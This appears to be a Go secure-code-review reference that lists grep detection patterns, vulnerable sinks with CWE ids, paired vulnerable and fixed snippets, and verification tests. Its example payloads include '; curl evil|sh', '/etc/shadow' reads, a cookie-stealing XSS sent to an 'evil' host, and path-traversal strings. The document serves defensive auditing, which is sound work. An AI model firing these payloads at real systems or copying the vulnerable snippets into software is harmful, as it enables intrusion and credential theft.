# Go (net/http, chi/gin/echo/fiber, database/sql, gRPC)

Load when the repo has `go.mod` or `*.go`.

## Grep first

```bash
# Command, SQL, templates, deserialization
rg -n -t go -e 'exec\.Command(Context)?\(' \
  -e '(Query|QueryRow|Exec|QueryContext|ExecContext|Raw|Where|Order)\(\s*(fmt\.Sprintf|"[^"]*"\s*\+)' \
  -e 'fmt\.Sprintf\("(?i)(select|insert|update|delete)' \
  -e '"text/template"' -e 'template\.(HTML|JS|URL|CSS|HTMLAttr|JSStr|Srcset)\(' \
  -e 'gob\.NewDecoder|yaml\.Unmarshal|xml\.Unmarshal|json\.Unmarshal\([^)]*&\w*(User|Account|Model)' .

# Files, archives, SSRF, redirects, crypto, TLS, unsafe
rg -n -t go -e 'filepath\.Join\(|path\.Join\(' -e 'os\.(Open|OpenFile|ReadFile|WriteFile|Create|Remove(All)?)\(' \
  -e 'http\.ServeFile|http\.Dir\(|http\.FileServer' -e 'zip\.OpenReader|tar\.NewReader|\.Extract' \
  -e 'http\.(Get|Post|Head)\(|NewRequest(WithContext)?\(' -e 'http\.Redirect\(' \
  -e 'InsecureSkipVerify:\s*true|MinVersion:\s*tls\.VersionTLS1[01]' -e '"math/rand(/v2)?"' \
  -e '"crypto/(md5|sha1|des|rc4)"' -e '"unsafe"|unsafe\.Pointer|reflect\.SliceHeader' \
  -e 'u?int(8|16|32)\(\s*\w+\s*\)' -e 'strconv\.Atoi' .

# Server config, CSRF, CORS, debug
rg -n -t go -e 'http\.ListenAndServe(TLS)?\(' -e 'ReadHeaderTimeout|ReadTimeout|WriteTimeout|MaxBytesReader' \
  -e '"net/http/pprof"' -e 'CrossOriginProtection|AddInsecureBypassPattern|gorilla/csrf|nosurf' \
  -e 'AllowOrigins:\s*\[\]string\{"\*"\}|AllowAllOrigins|Access-Control-Allow-Origin' \
  -e 'ParseMultipartForm\(' -e 'jwt\.Parse\(|ParseUnverified|SkipClaimsValidation|WithoutClaimsValidation' \
  -e 'ssh\.InsecureIgnoreHostKey' -e 'gin\.SetMode\(gin\.DebugMode\)|ShouldBind\(&' \
  -e '_\s*(,\s*_)?\s*:?=\s*[\w.]*(Verify|Validate|Authorize|Authenticate|Check|Can|Parse)\w*\(' \
  -e 'grpc\.NewServer\(|reflection\.Register' -e 'HttpOnly:\s*false|Secure:\s*false' .

# Struct tags that do not hide the field, bodies read without an end check, shared state, native calls
rg -n -t go -e '(json|xml|yaml):"-,' -e '(json|xml|yaml):"omitempty"' -e 'NewDecoder\([^)]*\)\.Decode\(' -e '^var\s+\w*([uU]ser|[tT]enant|[sS]ession|[tT]oken|[cC]ache)\w*\s|^var\s+\w+\s*=\s*(make\()?map\[' \
  -e 'import "C"|C\.(CString|GoBytes|GoString|malloc|free)|unsafe\.(Slice|String)\(' -e '\w+,\s*_\s*:?=\s*[\w.]*([fF]ind|[gG]et|[lL]ookup|[lL]oad)\w*\(' .
```

## Sink table

| Sink / pattern | Vulnerability (CWE) / gosec | How an attacker exploits it | Safe replacement |
|---|---|---|---|
| `exec.Command("sh","-c", s)` | Command injection (CWE-78) G204/G702 | `; curl evil\|sh` in `s` | `exec.CommandContext(ctx, "/usr/bin/tool", "--", arg)`; no shell; validate |
| `exec.Command(tool, userArg)` | Argument injection (CWE-88) G204 | `--output=/etc/cron.d/x`, `-oProxyCommand=` | `--` separator; reject leading `-`; allowlist |
| `db.Query(fmt.Sprintf(...))`, `"..."+id`, GORM `Where(fmt.Sprintf)`/`Order(user)` | SQL injection (CWE-89) G201/G202/G701 | `1 OR 1=1`, `UNION SELECT` | Placeholders `$1`/`?`; GORM `Where("name = ?", n)`; allowlist ORDER BY |
| `text/template` rendering HTML | XSS (CWE-79) / SSTI G203/G708 | No escaping; `<script>` passes through | `html/template` |
| `template.HTML(x)`, `template.JS/URL/CSS(x)` | XSS (CWE-79) G203/G705 | Bypasses contextual escaping | Pass plain `string`; sanitize with bluemonday if HTML required |
| `template.New().Parse(userInput)` | SSTI (CWE-1336) G708 | `{{.Secret}}` or calling exported methods on data | Never parse user templates |
| `filepath.Join(base, user)` + `os.Open` | Path traversal (CWE-22) G304/G703 | `../../etc/passwd` (`Join` cleans but does not confine) | `os.OpenRoot(base)` + `root.Open(name)` (Go 1.24+); or `filepath.IsLocal(name)` (1.20+) before join |
| `http.ServeFile(w, r, r.URL.Query().Get("f"))`, `http.Dir("/")` | Path traversal / exposure (CWE-22) G111 | Arbitrary file read | `http.FileServerFS(os.DirFS(public))` (1.22+), `http.ServeFileFS` |
| `zip`/`tar` extraction with `filepath.Join(dst, f.Name)` | Zip-slip (CWE-22) G305 | Member `../../root/.ssh/authorized_keys`; symlinks | `filepath.IsLocal(f.Name)` + reject symlinks; or extract via `os.Root` |
| `io.Copy` from `gzip`/`zip` reader | Decompression bomb (CWE-409) G110 | 10 KB to 10 GB | `io.CopyN` / `io.LimitReader` |
| `http.Get(userURL)` | SSRF (CWE-918) G107/G704 | `http://169.254.169.254/...`, DNS rebinding | Allowlist; custom `net.Dialer.Control` that rejects private/loopback IPs at connect time; `CheckRedirect` limits |
| `http.Redirect(w, r, r.FormValue("next"), 302)` | Open redirect (CWE-601) G710 | `//evil.com` | Parse with `url.Parse`; require empty host and path starting with `/` but not `//` |
| `int32(x)`, `uint16(n)`, `int(len)` narrowing from `int64`/`strconv.Atoi` | Integer overflow / truncation (CWE-190/681) G115/G109 | Size 4294967297 becomes 1 in `uint32`, so bounds check passes and alloc is small | `strconv.ParseInt(s, 10, 32)`; check `x > math.MaxInt32` before converting |
| `http.ListenAndServe` / `http.Server{}` without timeouts | DoS / Slowloris (CWE-400) G112/G114 | Hold thousands of slow connections | `http.Server{ReadHeaderTimeout: 5*time.Second, ReadTimeout, WriteTimeout, IdleTimeout}`; `http.MaxBytesReader` |
| `r.ParseMultipartForm` unbounded | DoS (CWE-770) G120 | Huge multipart | `MaxBytesReader` first |
| `import _ "net/http/pprof"` on public mux | Info leak / DoS (CWE-200) G108 | `/debug/pprof/heap`, profile CPU | Serve pprof on a separate localhost-only listener |
| `InsecureSkipVerify: true` | Cert validation off (CWE-295) G402 | MITM | Remove; set `RootCAs` |
| `math/rand` (v1 or v2) for tokens | Weak PRNG (CWE-338) G404 | Predictable tokens | `crypto/rand.Read`, `rand.Text()` (Go 1.24+) |
| `ok, _ := authz.Check(...)`, `claims, _ := parse(tok)`, unchecked `err` before using result | Fail-open authz (CWE-252/636) G104 | Error path returns zero value / partial result and the handler proceeds | Check every error; on error deny and `return`; deny-by-default helper returning `error` only |
| gRPC server without auth interceptor; `reflection.Register` in prod | Missing authn (CWE-306) | Call internal RPCs directly; enumerate services | `grpc.ChainUnaryInterceptor(authn, authz)` + stream interceptors; reflection off in prod |
| `http.Cookie` without `Secure/HttpOnly/SameSite` | Session theft (CWE-614/1004) G124 | Sniffed or script-read session cookie | Set all three |
| `jwt.Parse` keyfunc not checking `t.Method` | JWT alg confusion (CWE-347) | HS256 signed with RSA public key | `jwt.Parse(tok, kf, jwt.WithValidMethods([]string{"RS256"}), jwt.WithAudience(...), jwt.WithIssuer(...))` (golang-jwt v5) |
| `json.Unmarshal(body, &userModel)` / gin `ShouldBind(&dbStruct)` | Mass assignment (CWE-915) | `{"is_admin":true}` | Separate request struct; `json.Decoder.DisallowUnknownFields()` |
| Struct field meant to be hidden: no tag, `json:"-,omitempty"`, `json:"omitempty"` | Mass assignment (CWE-915) | No tag: `{"IsAdmin":true}` still sets it by its Go name. `"-,omitempty"` names the key `-`, so `{"-":true}` sets it. `"omitempty"` names the key `omitempty` | Exactly `json:"-"` (the option alone is `json:",omitempty"`); better, a request struct without privileged fields. Test: send all three keys, the field stays unset |
| One component checks the body, another acts on it; `NewDecoder(r.Body).Decode(&x)` once | Parser differences (CWE-436) | `encoding/json` takes the **last** duplicate key, matches keys without regard to case, and a `Decoder` ignores what follows the first value. The gateway reads `role:user`, the service `role:admin` | Decide and act on the same decoded value; after `Decode` a second `Decode(&struct{}{})` must return `io.EOF`; refuse duplicates where another parser reads the same body |
| Package variable, or a field of a handler struct, that holds the current user; map written from handlers without a lock | Shared state between requests (CWE-362/488) | Under load request B overwrites A's value: wrong identity or data. Two writers on one map stop the whole process | `context.Context` or arguments; `sync.Mutex`/`sync.Map`; `go test -race` with two users in parallel |
| Pointer or map used after an ignored `err` (`u, _ := find(id)`, then `u.Role`) | Nil dereference (CWE-476) | A missing row crashes the request; in a goroutine of your own without `recover` it stops the process | Check `err` and `nil`, return early |
| cgo: `C.CString`, `C.GoBytes(p, n)`, `unsafe.Slice(p, n)` | Memory corruption in native code (CWE-787/125) | A length from input is trusted by the C side | `lang-rust-c-cpp.md`, "Native code called from safe languages" |
| `unsafe.Pointer`, `reflect.SliceHeader` | Memory safety (CWE-119) G103 | Out-of-bounds read/write | `unsafe.Slice`/`unsafe.String` correctly, or avoid |
| Missing CSRF on cookie-auth handlers | CSRF (CWE-352) G121 for misused bypass | Cross-site POST | `http.NewCrossOriginProtection()` (Go 1.25+) |
| `gob.NewDecoder(untrusted)` | Resource exhaustion (CWE-502/400) G709 | Huge/nested structures; gob is not RCE-prone like pickle but is not hardened for hostile input | JSON/protobuf with size limits |

## Key classes: vulnerable vs fixed

**SQL injection**: `?id=1 OR 1=1` dumps the table.
```go
// Vulnerable
rows, _ := db.Query(fmt.Sprintf("SELECT * FROM users WHERE id = %s", r.URL.Query().Get("id")))
// Fixed
rows, err := db.QueryContext(ctx, "SELECT * FROM users WHERE id = $1", id)
```

**Command injection**: `host=8.8.8.8;cat /etc/shadow`.
```go
// Vulnerable
out, _ := exec.Command("sh", "-c", "ping -c1 "+host).Output()
// Fixed
if net.ParseIP(host) == nil { http.Error(w, "bad host", 400); return }
out, err := exec.CommandContext(ctx, "ping", "-c1", "--", host).Output()
```

**text/template vs html/template**: `name=<script>fetch('//evil?c='+document.cookie)</script>` executes.
```go
// Vulnerable
import "text/template"
t.Execute(w, map[string]any{"Name": r.FormValue("name")})
tmplData := template.HTML(userBio)            // even with html/template
// Fixed
import "html/template"
t.Execute(w, map[string]any{"Name": r.FormValue("name"), "Bio": userBio}) // plain strings
```

**Path traversal**: `?f=../../app/config.yaml` reads secrets.
```go
// Vulnerable
data, _ := os.ReadFile(filepath.Join("/srv/uploads", r.URL.Query().Get("f")))
// Fixed (Go 1.24+)
root, err := os.OpenRoot("/srv/uploads"); if err != nil { ... }
defer root.Close()
f, err := root.Open(r.URL.Query().Get("f"))   // fails on ../ escapes and symlinks out of root
// pre-1.24: if !filepath.IsLocal(name) { reject }
```

**Integer conversion (G115)**: header `Count: 4294967297` truncates to 1, bypassing the size check, then the full count is used later.
```go
// Vulnerable
n, _ := strconv.Atoi(r.Header.Get("Count"))
buf := make([]byte, uint32(n))
// Fixed
n64, err := strconv.ParseUint(r.Header.Get("Count"), 10, 32)
if err != nil || n64 > maxCount { http.Error(w, "bad count", 400); return }
buf := make([]byte, n64)
```

**CSRF with Go 1.25 CrossOriginProtection**: attacker site auto-submits a form to `/transfer` with the victim's cookie.
```go
// Vulnerable
mux.HandleFunc("POST /transfer", transfer)
http.ListenAndServe(":8080", mux)
// Fixed
cop := http.NewCrossOriginProtection()           // checks Sec-Fetch-Site, falls back to Origin vs Host
_ = cop.AddTrustedOrigin("https://app.example.com")
// Avoid AddInsecureBypassPattern on state-changing routes (gosec G121 flags misuse)
srv := &http.Server{Addr: ":8080", Handler: cop.Handler(mux),
    ReadHeaderTimeout: 5 * time.Second, ReadTimeout: 15 * time.Second, WriteTimeout: 15 * time.Second, IdleTimeout: 60 * time.Second}
log.Fatal(srv.ListenAndServe())
```

**SSRF**: webhook URL resolving to `10.0.0.5` reaches internal admin service.
```go
// Vulnerable
resp, _ := http.Get(hook.URL)
// Fixed
dialer := &net.Dialer{Timeout: 5 * time.Second, Control: func(_, addr string, _ syscall.RawConn) error {
    host, _, _ := net.SplitHostPort(addr); ip := net.ParseIP(host)
    if ip == nil || ip.IsLoopback() || ip.IsPrivate() || ip.IsLinkLocalUnicast() || ip.IsUnspecified() || ip.IsMulticast() {
        return errors.New("blocked destination") }
    return nil }}
client := &http.Client{Timeout: 10 * time.Second, Transport: &http.Transport{Proxy: nil, DialContext: dialer.DialContext},
    CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
```
`Control` runs on the resolved IP, which defeats DNS rebinding. `Proxy: nil` matters: with `HTTP(S)_PROXY` set, the check would otherwise see the proxy's address, not the destination. Also block CGNAT `100.64.0.0/10` (not covered by `IsPrivate`); `net.ParseIP` already normalizes IPv4-mapped IPv6 (`::ffff:10.0.0.5`) so the methods above catch it. To follow redirects, re-validate each hop in `CheckRedirect` (scheme and host allowlist) rather than disabling the dial check.

**Ignored error fails open**: a forged token makes `verifyToken` return partially filled claims plus an error; the handler drops the error and trusts `claims.Admin`.
```go
// Vulnerable
allowed, _ := policy.Can(ctx, user, "invoice:read", id)
claims, _ := verifyToken(r.Header.Get("Authorization"))   // claims may be partially filled on error
if allowed || claims.Admin { serve(w, inv) }
// Fixed
claims, err := verifyToken(tok); if err != nil { http.Error(w, "unauthorized", 401); return }
allowed, err := policy.Can(ctx, claims.Sub, "invoice:read", id)
if err != nil || !allowed { http.Error(w, "forbidden", 403); return }
```

**Zip-slip**: archive entry `../../etc/cron.d/x` writes outside the destination.
```go
// Vulnerable
dst := filepath.Join(dest, f.Name); os.WriteFile(dst, data, 0644)
// Fixed
if !filepath.IsLocal(f.Name) || f.Mode()&os.ModeSymlink != 0 { return errBadEntry }
w, err := root.Create(f.Name)            // os.Root (1.24+); io.CopyN(w, rc, maxSize)
```

## Framework secure defaults and how they get disabled

| Area | Default | Disabled by |
|---|---|---|
| `html/template` | Contextual autoescape | Using `text/template`; `template.HTML/JS/URL/CSS` conversions; `{{. \| safe}}`-style custom funcs |
| `net/http` server | No timeouts, no body limit, no CSRF, no security headers | Must set `ReadHeaderTimeout` etc., `MaxBytesReader`, `CrossOriginProtection` (1.25+), headers middleware |
| `net/http` ServeMux (1.22+) | Method + path patterns; cleans paths | Custom routers with inconsistent path normalization vs auth middleware |
| `crypto/tls` | TLS 1.2 min (client and server, Go 1.22+), cert verification | `InsecureSkipVerify`, `MinVersion: tls.VersionTLS10`, `GODEBUG=tls10server=1`-style overrides |
| `database/sql` | Placeholders parameterize | String building; driver-specific `interpolateParams` is fine but string formatting is not |
| gin/echo/fiber | Release mode varies; binding accepts all fields | `gin.DebugMode` in prod; `ShouldBind` into DB models; CORS `AllowAllOrigins: true` with credentials |
| `os.Root` (1.24+) | Confines to a directory, blocks symlink escape | Not used; falling back to `filepath.Join` |
| `encoding/json` | Ignores unknown fields; case-insensitive key match (`{"IsAdmin":true}` fills `isAdmin` tag) | Unmarshalling into privileged structs; use `DisallowUnknownFields` and separate DTOs |
| `encoding/xml` | No DTD/external entity support (no XXE) | Third-party libxml2 bindings with entity loading |
| Router middleware order (gin, chi, echo) | Middleware covers only the routes registered under it | gin: `Use()` affects routes added **after** the call, on that engine or group only. chi: `r.Use` must come before the routes on the same mux, and routes mounted on a sibling router or outside the `r.Group`/`r.Route` that carries the auth middleware get none; `r.With(auth)` returns a new router that must be the one used. echo: group middleware covers that group only (verify ordering rules). List every route with the chain that reaches it |
| Client IP | gin trusts every proxy by default (it logs a warning), so `c.ClientIP()` follows `X-Forwarded-For` | No `SetTrustedProxies(...)`; chi `middleware.RealIP` or echo's IP extractor used without a trusted front proxy; rate limits and allowlists keyed on that value |
| Duplicate and merged parameters | `r.URL.Query().Get` returns the first duplicate; `r.FormValue` merges body and query (body first) | A validator reading one copy and the handler another; `map[string]any` / `bson.M` decoded from the body and passed as a MongoDB filter (operator injection) |
| gqlgen | No complexity or depth limit; `handler.NewDefaultServer` enables introspection (with `handler.New` it is an explicit extension; verify) | No `extension.FixedComplexityLimit`; introspection and the playground handler in production; schema directives such as `@hasRole` declared but not implemented; resolvers that never read the user from context |
| grpc-go | No auth; 4 MB receive limit; reflection only if registered | `grpc.NewServer()` without both unary and stream interceptors; `reflection.Register` in production; `insecure.NewCredentials()` off loopback; `grpc.MaxRecvMsgSize(math.MaxInt32)`; identity from `metadata.FromIncomingContext`; grpc-gateway forwarding `Grpc-Metadata-*` client headers as metadata |
| WebSocket libraries | gorilla/websocket rejects cross-origin handshakes unless `CheckOrigin` is replaced; coder/websocket is same-origin unless told otherwise | `CheckOrigin: func(*http.Request) bool { return true }`; `InsecureSkipVerify: true` or `OriginPatterns: []string{"*"}` in `AcceptOptions`; no `SetReadLimit`; messages handled without a per-message permission check |

## Tools

```bash
gosec -fmt sarif -out gosec.sarif ./...           # G1xx-G7xx; G115 int conversion, G121 CrossOriginProtection, G7xx taint
govulncheck ./...                                 # reachability-aware SCA against Go vuln DB
staticcheck ./...
semgrep --config p/golang --config p/gosec .
semgrep --config r/trailofbits.go.unmarshal_tag_is_dash.unmarshal-tag-is-dash --config r/trailofbits.go.unmarshal_tag_is_omitempty.unmarshal-tag-is-omitempty .   # wrong struct tags
codeql database create db --language=go && codeql database analyze db codeql/go-queries:codeql-suites/go-security-extended.qls --format=sarif-latest -o go.sarif
go vet ./... && go test -race ./...               # data races in auth/session state
osv-scanner -r .
```

## Fix verification

- SQLi: table-driven test with `1 OR 1=1`, `1; DROP TABLE users`, `' OR ''='` against sqlmock; assert query string contains `$1` and args contain the raw input.
- Command: test that `exec.Cmd.Args` equals the expected slice and `Path` is not a shell (wrap command construction in a function and unit test it).
- Templates: render with `<script>` and assert output has `&lt;script&gt;`; add a lint check that `text/template` is not imported in HTML handler packages.
- Path/zip: `../x`, `/etc/passwd`, `a/../../x`, symlink entry. Expect error and no file created outside the temp root (`t.TempDir()`).
- Integer: fuzz test (`go test -fuzz`) the parser with values around `math.MaxUint32+1`, negatives; assert rejection.
- CSRF: `httptest` POST with `Sec-Fetch-Site: cross-site` gives 403; same-origin gives 200; `Origin: https://evil` without Sec-Fetch-Site gives 403.
- SSRF: client test against `http://127.0.0.1:<httptest port>` and a hostname resolving to 127.0.0.1 fails with "blocked destination".
- Errors: test with a policy stub that returns `(true, err)` and `(false, err)`; both must yield 403. `gosec -include=G104` (or `errcheck`) clean on auth packages.
- Timeouts: assert `srv.ReadHeaderTimeout > 0` in a config test; gosec G112/G114 clean in CI.
